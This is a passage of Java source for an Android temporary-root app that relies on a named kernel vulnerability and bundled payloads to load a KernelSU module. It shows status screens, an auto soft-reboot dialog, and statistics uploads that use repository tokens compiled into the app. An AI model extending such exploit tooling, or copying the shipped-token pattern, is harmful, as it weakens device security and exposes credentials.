            try { if (p != null) p.destroy(); } catch (Throwable ignored) {}
        }
    }

    private String securityPatchValue() {
        String value = Build.VERSION.SECURITY_PATCH;
        if (value == null || value.trim().isEmpty()) {
            value = systemProperty("ro.build.version.security_patch");
        }
        return value == null || value.trim().isEmpty() ? "—" : value.trim();
    }

    private String basebandValue() {
        String raw = Build.getRadioVersion();
        if (raw == null || raw.trim().isEmpty()) {
            raw = systemProperty("gsm.version.baseband");
        }
        if (raw == null || raw.trim().isEmpty() || "unknown".equalsIgnoreCase(raw.trim())) {
            return "—";
        }
        LinkedHashSet<String> parts = new LinkedHashSet<>();
        for (String part : raw.split("\\s*,\\s*")) {
            if (!part.trim().isEmpty()) parts.add(part.trim());
        }
        return parts.isEmpty() ? "—" : String.join(", ", parts);
    }

    private String formatUptimeHuman(long sec) {
        if (sec < 0) sec = 0;
        long days = sec / 86400;
        long hours = (sec % 86400) / 3600;
        long minutes = (sec % 3600) / 60;
        long seconds = sec % 60;
        if (days > 0) {
            return tr(days + " 天 " + hours + " 小时 " + minutes + " 分 " + seconds + " 秒",
                    days + "d " + hours + "h " + minutes + "m " + seconds + "s");
        }
        if (hours > 0) {
            return tr(hours + " 小时 " + minutes + " 分 " + seconds + " 秒",
                    hours + "h " + minutes + "m " + seconds + "s");
        }
        if (minutes > 0) {
            return tr(minutes + " 分 " + seconds + " 秒",
                    minutes + "m " + seconds + "s");
        }
        return tr(seconds + " 秒", seconds + "s");
    }

    private String detectBootloaderStatus() {
        String locked = systemProperty("ro.boot.flash.locked");
        String state = systemProperty("ro.boot.verifiedbootstate");
        String suffix = state.isEmpty() ? "" : " · " + state;
        if ("1".equals(locked)) return tr("已锁定" + suffix, "Locked" + suffix);
        if ("0".equals(locked)) return tr("已解锁" + suffix, "Unlocked" + suffix);
        if ("orange".equals(state)) return tr("已解锁 · orange", "Unlocked · orange");
        if ("green".equals(state) || "yellow".equals(state)) {
            return tr("已锁定 · " + state, "Locked · " + state);
        }
        if ("red".equals(state)) {
            return tr("校验失败 · red", "Verification failed · red");
        }
        return tr("未知", "Unknown");
    }

    private void refreshDeviceStatuses() {
        if (bootloaderValue == null && rootStatusValue == null && uptimeValue == null) return;
        new Thread(new Runnable() {
            public void run() {
                final String bootloader = detectBootloaderStatus();
                final long uptimeSecNow = SystemClock.elapsedRealtime() / 1000;
                String uptimeText = formatUptimeHuman(uptimeSecNow);
                if (isHonor90GtBestUptime(uptimeSecNow)) {
                    uptimeText += tr(" · 这个时间最合适", " · this is the ideal time");
                }
                final String uptime = uptimeText;
                ui.post(new Runnable() {
                    public void run() {
                        if (bootloaderValue != null) {
                            boolean unlocked = bootloader.contains("已解锁")
                                    || bootloader.contains("Unlocked")
                                    || bootloader.contains("orange");
                            bootloaderValue.setTextColor(unlocked ? C_ACCENT : C_TEXT);
                            bootloaderValue.setText(bootloader);
                        }
                        if (uptimeValue != null) uptimeValue.setText(uptime);
                    }
                });
                final boolean rooted = isTempRootActive();
                final boolean ksuLoaded = !rooted && isKsuModuleLoaded();
                ui.post(new Runnable() {
                    public void run() {
                        if (rootStatusValue != null) {
                            rootStatusValue.setTextColor(rooted ? C_ACCENT
                                    : (ksuLoaded ? C_WARN : C_MUTED));
                            rootStatusValue.setText(rooted
                                    ? tr("已获取临时 root", "Temporary root active")
                                    : (ksuLoaded
                                            ? tr("KSU 已加载，但本 APP 未获 su 授权（请在 SukiSU Nova 中授权）",
                                                    "KSU loaded, but su is not granted to this app "
                                                            + "(grant it in SukiSU Nova)")
                                            : tr("未获取临时 root",
                                                    "Temporary root not active")));
                        }
                    }
                });
            }
        }).start();
    }

    private void refreshSelinuxStatus() {
        if (selinuxValue == null) return;
        new Thread(new Runnable() {
            public void run() {
                final String value = querySelinuxFromChannel();
                if (value == null) return;
                ui.post(new Runnable() {
                    public void run() {
                        if (selinuxValue != null) {
                            selinuxValue.setTextColor(C_TEXT);
                            selinuxValue.setText(value);
                        }
                    }
                });
            }
        }).start();
    }

    private String querySelinuxFromChannel() {
        String out = null;
        try {
            if (!Shell.isUsb() && Shell.ready()) {
                out = Shell.exec("getenforce 2>/dev/null");
            }
        } catch (Throwable ignored) {}
        if (out == null && LocalAdb.isConnected()) {
            out = LocalAdb.exec("getenforce 2>/dev/null");
        }
        if (out == null) return null;
        if (out.contains("Enforcing")) return tr("强制模式", "Enforcing");
        if (out.contains("Permissive")) return tr("宽容模式", "Permissive");
        return null;
    }

    private Button makeButton(String text, int bg, int fg) {
        Button b = new Button(this);
        b.setText(text);
        b.setAllCaps(false);
        b.setTextColor(fg);
        b.setTextSize(14);
        b.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        b.setBackground(buttonBackground(bg));
        b.setPadding(dp(16), dp(12), dp(16), dp(12));
        b.setMinHeight(0);
        b.setMinWidth(0);
        b.setIncludeFontPadding(false);
        b.setStateListAnimator(null);
        return b;
    }

    private void addKernelRow(LinearLayout card, String currentKernel, String[] item) {
        boolean current = item[0].equals(currentKernel);
        boolean verified = "1".equals(item[3]);
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.VERTICAL);
        row.setBackground(rounded(current ? C_ROW_CURRENT : C_ROW,
                current ? C_ACCENT_DIM : C_STROKE));
        int p = dp(8);
        row.setPadding(p, p, p, p);

        TextView line1 = new TextView(this);
        line1.setText((current ? "● " : "○ ") + item[0]);
        line1.setTypeface(Typeface.MONOSPACE);
        line1.setTextSize(10);
        line1.setTextColor(current ? C_ACCENT : (verified ? C_TEXT : C_MUTED));
        row.addView(line1);

        TextView line2 = new TextView(this);
        line2.setText((current ? "当前设备 · " : "") + item[1]
                + " · 漏洞 CVE-2026-99491 · " + item[2]);
        line2.setTextSize(11);
        line2.setTextColor(current ? C_ACCENT : C_MUTED);
        line2.setPadding(0, dp(2), 0, 0);
        row.addView(line2);

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = dp(6);
        card.addView(row, lp);
    }

    private LinearLayout makeQuickCardBase() {
        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(rounded(C_CARD, C_STROKE, 18));
        int p = dp(12);
        card.setPadding(p, p, p, p);
        card.setClickable(true);
        card.setFocusable(true);
        return card;
    }

    private TextView quickText(String text, int color, int sizeSp) {
        TextView v = new TextView(this);
        v.setText(text);
        v.setTextColor(color);
        v.setTextSize(sizeSp);
        v.setLineSpacing(0f, 1.1f);
        return v;
    }

    private void updateQuickModel() {
        if (quickModelValue != null) {
            quickModelValue.setText(targetModelName);
        }
        if (quickModelCaption != null) {
            String preferred = preferredChainForKernel(targetKernelRelease);
            String suffix;
            if (preferred == null) {
                suffix = tr("未内置载荷", "no bundled payload");
                quickModelCaption.setTextColor(C_RED);
            } else if (!targetKernelRelease.equals(currentKernel())) {
                suffix = tr("与当前不一致", "does not match current");
                quickModelCaption.setTextColor(C_WARN);
            } else {
                suffix = tr("点击切换", "Tap to change");
                quickModelCaption.setTextColor(C_MUTED);
            }
            quickModelCaption.setText(kernelVersionForRelease(targetKernelRelease)
                    + " · " + suffix);
        }
        refreshQuickRate();
        refreshRootStatsCard();
        equalizeQuickCards();
    }

    private void equalizeQuickCards() {
        if (quickModelCard == null || quickManagerCard == null) return;
        final LinearLayout[] cards = {quickModelCard, quickManagerCard};
        for (LinearLayout card : cards) {
            LinearLayout.LayoutParams lp =
                    (LinearLayout.LayoutParams) card.getLayoutParams();
            if (lp != null && lp.height != LinearLayout.LayoutParams.WRAP_CONTENT) {
                lp.height = LinearLayout.LayoutParams.WRAP_CONTENT;
                card.setLayoutParams(lp);
            }
        }
        quickModelCard.post(new Runnable() {
            public void run() {
                int height = 0;
                for (LinearLayout card : cards) {
                    height = Math.max(height, card.getHeight());
                }
                if (height <= 0) return;
                for (LinearLayout card : cards) {
                    LinearLayout.LayoutParams lp =
                            (LinearLayout.LayoutParams) card.getLayoutParams();
                    if (lp.height != height) {
                        lp.height = height;
                        card.setLayoutParams(lp);
                    }
                }
            }
        });
    }

    private void addQuickRow(LinearLayout root) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setBaselineAligned(false);
        row.setGravity(Gravity.TOP);

        LinearLayout model = makeQuickCardBase();
        quickModelCard = model;
        TextView ml = quickText(tr("01 机型 / 内核", "01 MODEL / KERNEL"), C_MUTED, 9);
        ml.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        model.addView(ml);
        quickModelValue = quickText(targetModelName, C_TEXT, 14);
        quickModelValue.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        quickModelValue.setPadding(0, dp(6), 0, 0);
        model.addView(quickModelValue);
        quickModelCaption = quickText("", C_MUTED, 9);
        quickModelCaption.setPadding(0, dp(4), 0, 0);
        model.addView(quickModelCaption);
        quickModelRate = quickText("", C_ACCENT, 9);
        quickModelRate.setPadding(0, dp(4), 0, 0);
        model.addView(quickModelRate);
        model.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                showModelChooser();
            }
        });
        LinearLayout.LayoutParams l1 = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        l1.rightMargin = dp(7);
        row.addView(model, l1);

        LinearLayout manager = makeQuickCardBase();
        quickManagerCard = manager;
        LinearLayout managerHead = new LinearLayout(this);
        managerHead.setOrientation(LinearLayout.HORIZONTAL);
        managerHead.setGravity(Gravity.CENTER_VERTICAL);
        TextView mlabel = quickText(tr("02 管理器", "02 MANAGER"), C_MUTED, 9);
        mlabel.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        managerHead.addView(mlabel, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        managerPill = quickText("", C_ACCENT, 9);
        managerPill.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        managerPill.setBackground(rounded(C_ROW_CURRENT, C_STROKE, 18));
        managerPill.setPadding(dp(9), dp(4), dp(9), dp(4));
        managerPill.setClickable(true);
        managerPill.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                showManagerChooser();
            }
        });
        managerHead.addView(managerPill);
        manager.addView(managerHead);
        managerStatusView = quickText("", C_TEXT, 14);
        managerStatusView.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        managerStatusView.setPadding(0, dp(6), 0, 0);
        manager.addView(managerStatusView);
        managerActionView = quickText("", C_MUTED, 9);
        managerActionView.setPadding(0, dp(4), 0, 0);
        manager.addView(managerActionView);
        manager.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                activateSelectedManager();
            }
        });
        row.addView(manager, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        rlp.bottomMargin = dp(14);
        root.addView(row, rlp);
        updateQuickModel();
    }

    private LinearLayout makeSuccessHero() {
        LinearLayout hero = new LinearLayout(this);
        hero.setOrientation(LinearLayout.HORIZONTAL);
        hero.setGravity(Gravity.CENTER_VERTICAL);
        GradientDrawable bg = new GradientDrawable(
                GradientDrawable.Orientation.TL_BR,
                new int[]{C_HERO_BG_TOP, C_HERO_BG_BOTTOM});
        bg.setCornerRadius(dp(24));
        bg.setStroke(dp(1), C_HERO_STROKE);
        hero.setBackground(bg);
        int p = dp(18);
        hero.setPadding(p, p, p, p);

        LinearLayout left = new LinearLayout(this);
        left.setOrientation(LinearLayout.VERTICAL);
        LinearLayout badges = new LinearLayout(this);
        badges.setOrientation(LinearLayout.HORIZONTAL);
        badges.setGravity(Gravity.CENTER_VERTICAL);

        TextView lkm = new TextView(this);
        lkm.setText("LKM");
        lkm.setTextColor(C_HERO_BADGE_FG);
        lkm.setTextSize(12);
        lkm.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        lkm.setBackground(rounded(C_HERO_BADGE, 0, 20));
        lkm.setPadding(dp(12), dp(4), dp(12), dp(4));
        badges.addView(lkm);

        TextView mode = new TextView(this);
        mode.setText(tr("临时 root", "Temporary root"));
        mode.setTextColor(C_HERO_STATE_TEXT);
        mode.setTextSize(12);
        mode.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        mode.setBackground(rounded(C_HERO_STATE_BG, 0, 20));
        mode.setPadding(dp(12), dp(4), dp(12), dp(4));
        LinearLayout.LayoutParams mlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        mlp.leftMargin = dp(8);
        badges.addView(mode, mlp);
        left.addView(badges);

        TextView title = new TextView(this);
        title.setText(tr("提权成功", "Root succeeded"));
        title.setTextColor(C_HERO_TEXT);
        title.setTextSize(27);
        title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        title.setPadding(0, dp(8), 0, 0);
        left.addView(title);

        TextView ver = new TextView(this);
        ver.setText(tr("版本: ", "Version: ") + appVersionShort());
        ver.setTextColor(C_HERO_MUTED);
        ver.setTextSize(12);
        ver.setPadding(0, dp(4), 0, 0);
        left.addView(ver);

        hero.addView(left, new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        ImageView check = new ImageView(this);
        int icon = getResources().getIdentifier(
                "ic_success_check", "drawable", getPackageName());
        if (icon != 0) check.setImageResource(icon);
        check.setColorFilter(C_HERO_CHECK);
        check.setScaleType(ImageView.ScaleType.CENTER_INSIDE);
        check.setAdjustViewBounds(true);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(dp(94), dp(94));
        clp.leftMargin = dp(12);
        hero.addView(check, clp);
        return hero;
    }

    private String appVersionShort() {
        try {
            PackageInfo pi = getPackageManager().getPackageInfo(getPackageName(), 0);
            return pi.versionName == null ? "?" : pi.versionName;
        } catch (Throwable t) {
            return "?";
        }
    }

    private static String readBootId() {
        try {
            BufferedReader r = new BufferedReader(new InputStreamReader(
                    new FileInputStream("/proc/sys/kernel/random/boot_id"), "UTF-8"));
            try {
                String s = r.readLine();
                return s == null ? "" : s.trim();
            } finally {
                r.close();
            }
        } catch (Throwable t) {
            return "";
        }
    }

    private void showRootSuccessHero() {
        if (successHero != null) successHero.setVisibility(View.VISIBLE);
        setStatusCard(tr("Root 已就绪", "Root ready"),
                tr("复用本次启动已加载的模块", "Reuse the module loaded during this boot"),
                tr("已提权", "Rooted"), C_ACCENT, 100);
        String boot = readBootId();
        if (!boot.isEmpty()) {
            getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                    .putString("root_success_boot", boot).apply();
        }
        refreshDeviceStatuses();
    }

    private void showRootResultCard(final boolean already, final String pkg,
                                    final String managerName) {
        final Dialog[] holder = new Dialog[1];
        final boolean[] autoFired = {false};
        final int[] remaining = {10};
        final Runnable[] tick = new Runnable[1];
        final TextView[] countdownView = new TextView[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                already ? "KernelSU 系内核模块已经加载，su 可用，无需再次提权。"
                        : "KernelSU 系内核模块已加载，root 权限已获得。",
                already ? "The KernelSU-family kernel module is already loaded and su is available; "
                        + "no need to root again."
                        : "The KernelSU-family kernel module is loaded and root access is available."),
                C_ACCENT);
        LinearLayout info = new LinearLayout(this);
        info.setOrientation(LinearLayout.VERTICAL);
        info.setBackground(rounded(C_ROW, C_STROKE, 14));
        info.setPadding(dp(12), dp(10), dp(12), dp(10));
        addPair(info, tr("管理器", "Manager"), managerName == null ? "KernelSU" : managerName,
                C_TEXT);
        addPair(info, tr("su 状态", "su status"), tr("可用", "Available"), C_ACCENT);
        addPair(info, tr("有效期", "Validity"), tr("本次开机", "This boot"), C_TEXT);
        content.addView(info);
        addNote(content, tr(
                already ? "可直接打开 " + managerName + " 管理器确认「工作中」状态和超级用户授权。"
                        : "请在 " + managerName + " 管理器中确认状态显示「工作中」，"
                        + "并在「超级用户」里给需要的应用授权。",
                already ? "Open the " + managerName + " manager to confirm the Working state and "
                        + "superuser grants."
                        : "Open the " + managerName + " manager, confirm the Working state, and grant "
                        + "superuser access to the apps you need."));
        if (already) {
            addCallout(content, tr(
                    "本次 root 仅对当前开机有效，完整重启后会失效；"
                            + "软重启只重启 Android 用户空间，不会卸载内核模块，临时 root 会保留。",
                    "This root is valid only for the current boot and is lost after a full reboot. "
                            + "A soft reboot restarts Android userspace without unloading the kernel "
                            + "module, so temporary root is kept."),
                    C_MUTED);
        } else {
            boolean honey = honeyLabelForKernel(currentKernel()) != null;
            String why = honey
                    ? "为什么需要软重启：HOneClick 125 先加载 SukiSU Nova 内核模块，"
                    + "SukiSU Nova 管理器和 Android 系统服务需要重启用户空间才能重新识别新模块与 root 权限。"
                    : "为什么需要软重启：临时 root 由当前内核中的模块提供，"
                    + "管理器需要重启 Android 用户空间才能重新识别该模块。";
            String soft = "软重启的作用：只重启 Android 用户空间（zygote / 系统服务），"
                    + "不重启内核、不卸载内核模块，所以临时 root 不会丢失；"
                    + "普通重启或关机才会失去临时 root。";
            addCallout(content, tr(why + "\n\n" + soft,
                    (honey
                            ? "Why a soft reboot: HOneClick 125 loads the SukiSU Nova kernel module "
                            + "first; the manager and Android system services must restart their "
                            + "userspace to recognize the new module and root permission.\n\n"
                            : "Why a soft reboot: temporary root is provided by the module in the "
                            + "current kernel; the manager must restart Android userspace to "
                            + "recognize it.\n\n")
                            + "What it does: only Android userspace (zygote / system services) is "
                            + "restarted. The kernel is not rebooted and the module is not "
                            + "unloaded, so temporary root is kept; a normal reboot or power-off "
                            + "loses it."), C_MUTED);
        }
        if (pkg != null) {
            Button open = makeButton(tr("打开 root 管理器", "Open root manager"),
                    C_BTN, C_TEXT);
            open.setOnClickListener(new View.OnClickListener() {
                public void onClick(View v) {
                    if (holder[0] != null) holder[0].dismiss();
                    openManager(pkg);
                }
            });
            content.addView(open, dialogButtonParams());
        }
        if (!already) {
            countdownView[0] = new TextView(this);
            countdownView[0].setText(tr("10 秒后自动软重启…", "Soft reboot in 10s…"));
            countdownView[0].setTextColor(C_ACCENT);
            countdownView[0].setTextSize(13);
            countdownView[0].setTypeface(Typeface.create("sans-serif-medium", Typeface.BOLD));
            countdownView[0].setPadding(0, dp(8), 0, dp(4));
            content.addView(countdownView[0]);
            LinearLayout actions = new LinearLayout(this);
            actions.setOrientation(LinearLayout.HORIZONTAL);
            Button cancel = makeButton(tr("取消", "Cancel"), C_BTN, C_TEXT);
            cancel.setOnClickListener(new View.OnClickListener() {
                public void onClick(View v) {
                    autoFired[0] = true;
                    if (tick[0] != null) ui.removeCallbacks(tick[0]);
                    if (holder[0] != null) holder[0].dismiss();
                }
            });
            Button reboot = makeButton(tr("立即软重启", "Soft reboot now"),
                    C_ACCENT, C_ACCENT_FG);
            reboot.setOnClickListener(new View.OnClickListener() {
                public void onClick(View v) {
                    autoFired[0] = true;
                    if (tick[0] != null) ui.removeCallbacks(tick[0]);
                    if (holder[0] != null) holder[0].dismiss();
                    executePowerAction(SOFT_REBOOT_CMD, tr("软重启", "Soft reboot"));
                }
            });
            LinearLayout.LayoutParams blp1 = new LinearLayout.LayoutParams(0,
                    LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
            blp1.rightMargin = dp(6);
            actions.addView(cancel, blp1);
            LinearLayout.LayoutParams blp2 = new LinearLayout.LayoutParams(0,
                    LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
            blp2.leftMargin = dp(6);
            actions.addView(reboot, blp2);
            content.addView(actions, dialogButtonParams());
        }
        showCardDialog("ROOT",
                already ? tr("已处于 root 状态", "Already rooted")
                        : tr("提权成功", "Root succeeded"),
                already ? tr("临时 root 已生效", "Temporary root is active")
                        : tr("本次开机有效", "Valid for this boot"),
                content, "", already ? tr("关闭", "Close") : "", holder, null,
                already ? 0.56f : 0.74f);
        if (!already && holder[0] != null) {
            holder[0].setOnDismissListener(new DialogInterface.OnDismissListener() {
                public void onDismiss(DialogInterface d) {
                    autoFired[0] = true;
                    if (tick[0] != null) ui.removeCallbacks(tick[0]);
                }
            });
            tick[0] = new Runnable() {
                public void run() {
                    if (autoFired[0] || holder[0] == null || !holder[0].isShowing()) return;
                    if (remaining[0] <= 1) {
                        autoFired[0] = true;
                        try { holder[0].dismiss(); } catch (Throwable ignored) {}
                        executePowerAction(SOFT_REBOOT_CMD, tr("软重启", "Soft reboot"));
                        return;
                    }
                    remaining[0]--;
                    if (countdownView[0] != null) {
                        countdownView[0].setText(tr(
                                remaining[0] + " 秒后自动软重启…",
                                "Soft reboot in " + remaining[0] + "s…"));
                    }
                    ui.postDelayed(tick[0], 1000L);
                }
            };
            ui.postDelayed(tick[0], 1000L);
        }
    }

    private String rootStatsKey() {
        String raw = Build.FINGERPRINT + "|" + currentKernel();
        return Integer.toHexString(raw.hashCode());
    }

    private int[] loadRootStats() {
        int[] stats = repoRootRate.get(Build.MODEL + "|" + currentKernel());
        return stats == null ? new int[]{0, 0} : stats;
    }

    private void recordRootAttempt(boolean success) {
        SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        String key = rootStatsKey();
        int attempts = sp.getInt("root_attempts_" + key, 0) + 1;
        int successes = sp.getInt("root_successes_" + key, 0) + (success ? 1 : 0);
        sp.edit()
                .putInt("root_attempts_" + key, attempts)
                .putInt("root_successes_" + key, successes)
                .apply();
    }

    private void refreshRemoteRootRate() {
        long now = SystemClock.elapsedRealtime();
        if (repoRateFetching || now - repoRateLastFetch < 60000L) return;
        repoRateFetching = true;
        repoRateLastFetch = now;
        new Thread(new Runnable() {
            public void run() {
                String[] urls = {
                        "https://raw.githubusercontent.com/" + UploadTokens.GITHUB_REPO
                                + "/main/community/stats/root-rate.json",
                        "https://gitee.com/" + UploadTokens.GITEE_REPO
                                + "/raw/main/community/stats/root-rate.json"
                };
                for (String url : urls) {
                    try {
                        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
                        c.setConnectTimeout(15000);
                        c.setReadTimeout(20000);
                        int code = c.getResponseCode();
                        if (code == 200) {
                            BufferedReader br = new BufferedReader(new InputStreamReader(
                                    c.getInputStream(), StandardCharsets.UTF_8));
                            StringBuilder sb = new StringBuilder();
                            String line;
                            while ((line = br.readLine()) != null) sb.append(line).append('\n');
                            br.close();
                            c.disconnect();
                            org.json.JSONObject obj = new org.json.JSONObject(sb.toString());
                            java.util.Iterator<String> it = obj.keys();
                            while (it.hasNext()) {
                                String k = it.next();
                                org.json.JSONObject v = obj.optJSONObject(k);
                                if (v == null) continue;
                                int a = v.optInt("attempts", 0);
                                int sc = v.optInt("successes", 0);
                                if (a > 0) repoRootRate.put(k, new int[]{a, sc});
                            }
                            break;
                        }
                        c.disconnect();
                    } catch (Throwable ignored) {}
                }
                repoRateFetching = false;
                ui.post(new Runnable() {
                    public void run() { refreshRootStatsCard(); }
                });
            }
        }).start();
    }

    private void uploadRootStatsAsync(final String chain, final String managerPkg) {
        new Thread(new Runnable() {
            public void run() {
                try {
                    SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
                    String key = rootStatsKey();
                    int attempts = sp.getInt("root_attempts_" + key, 0);
                    int successes = sp.getInt("root_successes_" + key, 0);
                    int upA = sp.getInt("root_upload_attempts_" + key, 0);
                    int upS = sp.getInt("root_upload_successes_" + key, 0);
                    int da = attempts - upA;
                    int ds = successes - upS;
                    if (da <= 0 || ds <= 0) return;
                    String ghTok = UploadTokens.GITHUB_TOKEN == null
                            ? "" : UploadTokens.GITHUB_TOKEN.trim();
                    String gyTok = UploadTokens.GITEE_TOKEN == null
                            ? "" : UploadTokens.GITEE_TOKEN.trim();
                    final String ghRes = ghTok.isEmpty() ? "no-token"
                            : updateRootRateGitHub(ghTok, da, ds);
                    final String gyRes = gyTok.isEmpty() ? "no-token"
                            : updateRootRateGitee(gyTok, da, ds);
                    boolean anyOk = "OK".equals(ghRes) || "OK".equals(gyRes);
                    if (anyOk) {
                        sp.edit()
                                .putInt("root_upload_attempts_" + key, upA + da)
                                .putInt("root_upload_successes_" + key, upS + ds)
                                .apply();
                    }
                    append("[*] 成功率统计" + (anyOk ? "已自动上传" : "上传失败")
                            + "（+" + da + " 次尝试 / +" + ds + " 成功，"
                            + "GitHub=" + ghRes + "，Gitee=" + gyRes + "）\n");
                    if (anyOk) {
                        ui.postDelayed(new Runnable() {
                            public void run() {
                                repoRateLastFetch = 0;
                                refreshRemoteRootRate();
                            }
                        }, 8000L);
                    }
                } catch (Throwable ignored) {}
            }
        }).start();
    }

    private static void mergeRootRate(org.json.JSONObject obj, String key, int da, int ds) {
        try {
            org.json.JSONObject e = obj.optJSONObject(key);
            int a = e == null ? 0 : e.optInt("attempts", 0);
            int sc = e == null ? 0 : e.optInt("successes", 0);
            a += da;
            sc += ds;
            org.json.JSONObject n = new org.json.JSONObject();
            n.put("attempts", a);
            n.put("successes", sc);
            n.put("rate", a > 0 ? Math.round(sc * 100f / a) : 0);
            obj.put(key, n);
        } catch (Throwable ignored) {}
    }

    private String updateRootRateGitHub(String token, int da, int ds) {
        String api = "https://api.github.com/repos/" + UploadTokens.GITHUB_REPO
                + "/contents/community/stats/root-rate.json";
        for (int attempt = 0; attempt < 4; attempt++) {
            HttpURLConnection g = null;
            try {
                g = (HttpURLConnection) new URL(api + "?ref=main").openConnection();
                g.setConnectTimeout(20000);
                g.setReadTimeout(30000);
                g.setRequestProperty("Authorization", "Bearer " + token);
                g.setRequestProperty("Accept", "application/vnd.github+json");
                int gc = g.getResponseCode();
                String sha = "";
                org.json.JSONObject obj = new org.json.JSONObject();
                if (gc == 200) {
                    BufferedReader br = new BufferedReader(new InputStreamReader(
                            g.getInputStream(), StandardCharsets.UTF_8));
                    StringBuilder sb = new StringBuilder();
                    String line;
                    while ((line = br.readLine()) != null) sb.append(line).append('\n');
                    br.close();
                    org.json.JSONObject r = new org.json.JSONObject(sb.toString());
                    sha = r.optString("sha", "");
                    String content = r.optString("content", "").replaceAll("\\s+", "");
                    if (!content.isEmpty()) {
                        byte[] raw = Base64.decode(content, Base64.DEFAULT);
                        obj = new org.json.JSONObject(new String(raw, StandardCharsets.UTF_8));
                    }
                } else if (gc != 404) {
                    g.disconnect();
                    return "HTTP " + gc;
                }
                g.disconnect();
                g = null;
                mergeRootRate(obj, Build.MODEL + "|" + currentKernel(), da, ds);
                String content = Base64.encodeToString(
                        obj.toString(2).getBytes(StandardCharsets.UTF_8), Base64.NO_WRAP);
                String payload = "{\"message\":\"stats: update root-rate.json\","
                        + "\"content\":\"" + content + "\",\"branch\":\"main\""
                        + (sha.isEmpty() ? "" : ",\"sha\":\"" + sha + "\"") + "}";
                HttpURLConnection p = (HttpURLConnection) new URL(api).openConnection();
                p.setRequestMethod("PUT");
                p.setConnectTimeout(20000);
                p.setReadTimeout(60000);
                p.setDoOutput(true);
                p.setRequestProperty("Authorization", "Bearer " + token);
                p.setRequestProperty("Accept", "application/vnd.github+json");
                p.setRequestProperty("Content-Type", "application/json");
                OutputStream os = p.getOutputStream();
                os.write(payload.getBytes(StandardCharsets.UTF_8));
                os.close();
                int code = p.getResponseCode();
                if (code == 200 || code == 201) { p.disconnect(); return "OK"; }
                String err = readHttpError(p);
                p.disconnect();
                if (code != 409 && code != 422) return "HTTP " + code + " " + err;
            } catch (Throwable t) {
                if (g != null) { try { g.disconnect(); } catch (Throwable ignored) {} }
                return "failed: " + t;
            }
        }
        return "conflict";
    }

    private String updateRootRateGitee(String token, int da, int ds) {
        String api = "https://gitee.com/api/v5/repos/" + UploadTokens.GITEE_REPO
                + "/contents/community/stats/root-rate.json";
        String encTok;
        try { encTok = java.net.URLEncoder.encode(token, "UTF-8"); }
        catch (Throwable t) { return "failed: " + t; }
        for (int attempt = 0; attempt < 4; attempt++) {
            HttpURLConnection g = null;
            try {
                g = (HttpURLConnection) new URL(api + "?access_token=" + encTok).openConnection();
                g.setConnectTimeout(20000);
                g.setReadTimeout(30000);
                int gc = g.getResponseCode();
                String sha = "";
                org.json.JSONObject obj = new org.json.JSONObject();
                if (gc == 200) {
                    BufferedReader br = new BufferedReader(new InputStreamReader(
                            g.getInputStream(), StandardCharsets.UTF_8));
                    StringBuilder sb = new StringBuilder();
                    String line;
                    while ((line = br.readLine()) != null) sb.append(line).append('\n');
                    br.close();
                    org.json.JSONObject r = new org.json.JSONObject(sb.toString());
                    sha = r.optString("sha", "");
                    String content = r.optString("content", "").replaceAll("\\s+", "");
                    if (!content.isEmpty()) {
                        byte[] raw = Base64.decode(content, Base64.DEFAULT);
                        obj = new org.json.JSONObject(new String(raw, StandardCharsets.UTF_8));
                    }
                } else if (gc != 404) {
                    g.disconnect();
                    return "HTTP " + gc;
                }
                g.disconnect();
                g = null;
                mergeRootRate(obj, Build.MODEL + "|" + currentKernel(), da, ds);
                String content = Base64.encodeToString(
                        obj.toString(2).getBytes(StandardCharsets.UTF_8), Base64.NO_WRAP);
                String body = "access_token=" + encTok
                        + "&content=" + java.net.URLEncoder.encode(content, "UTF-8")
                        + "&message=" + java.net.URLEncoder.encode(
                                "stats: update root-rate.json", "UTF-8")
                        + (sha.isEmpty() ? "" : "&sha=" + java.net.URLEncoder.encode(sha, "UTF-8"));
                HttpURLConnection p = (HttpURLConnection) new URL(api).openConnection();
                p.setRequestMethod(sha.isEmpty() ? "POST" : "PUT");
                p.setConnectTimeout(20000);
                p.setReadTimeout(60000);
                p.setDoOutput(true);
